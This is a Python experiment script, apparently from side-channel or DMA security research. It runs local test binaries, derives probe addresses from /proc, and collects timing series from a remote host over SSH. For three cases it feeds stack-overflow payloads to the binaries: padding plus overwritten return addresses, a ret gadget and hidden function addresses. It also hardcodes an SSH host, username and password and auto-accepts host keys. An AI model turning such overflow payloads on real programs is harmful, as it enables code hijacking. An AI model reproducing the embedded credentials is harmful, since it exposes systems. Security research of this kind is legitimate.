#!/usr/bin/env python3
"""Collect hotspot series with ORACLE-FREE probes.

Probe addresses come only from /proc (libc base, [heap] base, main_arena,
tcache_perthread_struct).  The workload is never asked for an address.

spec = case:binary:kind     kind in {heap, easy01, easy02, overflow1}
"""
import os, signal, struct, subprocess, sys, time
from pathlib import Path

import paramiko

BASE = Path('/home/riscv/paper/20250916-dma/upload')
TDIR = Path('/tmp/opencode')
DUR = float(os.environ.get('SERIES_DUR', '8'))
PREFIX = os.environ.get('SERIES_PREFIX', 'meta1')
WARM = float(os.environ.get('SERIES_WARM', '1.2'))

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
ssh.connect('166.111.238.97', username='uisrc', password='root', timeout=10)
sftp = ssh.open_sftp()
sftp.put(str(TDIR / 'probe_series2.py'), '/tmp/probe_series2.py')


def ret_gadget(binary):
    for line in subprocess.check_output(['objdump', '-d', binary], text=True).splitlines():
        if line.strip().endswith(('ret', 'retq')):
            return int(line.split(':')[0].strip(), 16)
    raise SystemExit('no ret gadget')


def hold_loop(binary):
    import re
    for line in subprocess.check_output(['objdump', '-d', binary], text=True).splitlines():
        m = re.search(r'jmp\s+([0-9a-f]+)', line)
        if m and ':' in line:
            try:
                addr = int(line.split(':')[0].strip(), 16)
            except ValueError:
                continue
            if int(m.group(1), 16) == addr:
                return addr
    raise SystemExit('no hold loop')


def not_called(binary, name='not_called'):
    for line in subprocess.check_output(['nm', binary], text=True).splitlines():
        if line.endswith(' ' + name):
            return int(line.split()[0], 16)
    raise SystemExit('no ' + name)


def one(case, binary, kind, rep):
    binary = str(Path(binary).resolve())
    addr = TDIR / f'maddr_{case}_{rep}.txt'
    go = TDIR / f'mgo_{case}_{rep}.txt'
    for f in (addr, go):
        if f.exists():
            f.unlink()

    if kind == 'heap':
        argv = [binary, str(addr), str(go)]
        env = dict(os.environ)
    else:
        argv = [binary]
        env = dict(os.environ, LD_PRELOAD=str(TDIR / 'libshim.so'),
                   SHIM_ADDRS=str(addr))

    p = subprocess.Popen(['taskset', '-c', '0'] + argv, stdin=subprocess.PIPE,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                         env=env, start_new_session=True)

    if kind == 'heap':
        for _ in range(60):
            if addr.exists() and addr.stat().st_size > 0:
                break
            if p.poll() is not None:
                break
            time.sleep(0.05)
    else:
        for _ in range(60):
            if addr.exists() and addr.stat().st_size > 0:
                break
            if p.poll() is not None:
                break
            time.sleep(0.05)

    time.sleep(WARM)

    tgt = TDIR / f'targets_{case}_{rep}.txt'
    r = subprocess.run(['sudo', '-n', 'python3', str(TDIR / 'make_targets_meta.py'),
                        str(p.pid), str(tgt)], capture_output=True, text=True)
    if r.returncode != 0:
        print(case, rep, 'map failed:', r.stderr.strip()[:300], flush=True)
        os.killpg(os.getpgid(p.pid), signal.SIGKILL); p.wait()
        return False
    for line in r.stderr.splitlines():
        if line.startswith('# verify') or 'no [heap]' in line:
            print(' ', line, flush=True)

    sftp.put(str(tgt), f'/tmp/targets_{case}_{rep}.txt')
    cmd = f'python3 /tmp/probe_series2.py /tmp/targets_{case}_{rep}.txt {DUR}'
    _in, stdout, _err = ssh.exec_command(cmd, timeout=int(DUR) + 60)
    header = stdout.readline()

    time.sleep(1.4)
    subprocess.run(['taskset', '-c', '0', str(TDIR / 'flush_prog')], check=False)
    time.sleep(0.7)

    if kind == 'heap':
        go.write_text('go')
    elif kind == 'easy01':
        p.stdin.write(b'A' * 128 + struct.pack('<Q', 0xdeadbabebeefc0de)); p.stdin.flush()
    elif kind == 'easy02':
        p.stdin.write(b'A' * 136 + struct.pack('<Q', ret_gadget(binary))
                      + struct.pack('<Q', not_called(binary))); p.stdin.flush()
    elif kind == 'overflow1':
        p.stdin.write(b'A' * 520 + struct.pack('<Q', not_called(binary, 'hidden_print'))
                      + struct.pack('<Q', hold_loop(binary))); p.stdin.flush()

    data = header + stdout.read().decode()
    (BASE / f'data/{PREFIX}_{case}_{rep}.csv').write_text(data)
    n = len(data.splitlines()) - 1
    try:
        os.killpg(os.getpgid(p.pid), signal.SIGKILL)
    except ProcessLookupError:
        pass
    p.wait()
    time.sleep(1.5)
    print(case, rep, 'rows', n, flush=True)
    return True


if __name__ == '__main__':
    jobs = []
    for spec in sys.argv[1:]:
        case, binary, kind, reps = spec.split(':')
        for r in range(1, int(reps) + 1):
            jobs.append((case, binary, kind, r))
    for case, binary, kind, r in jobs:
        one(case, binary, kind, r)
    sftp.close(); ssh.close()
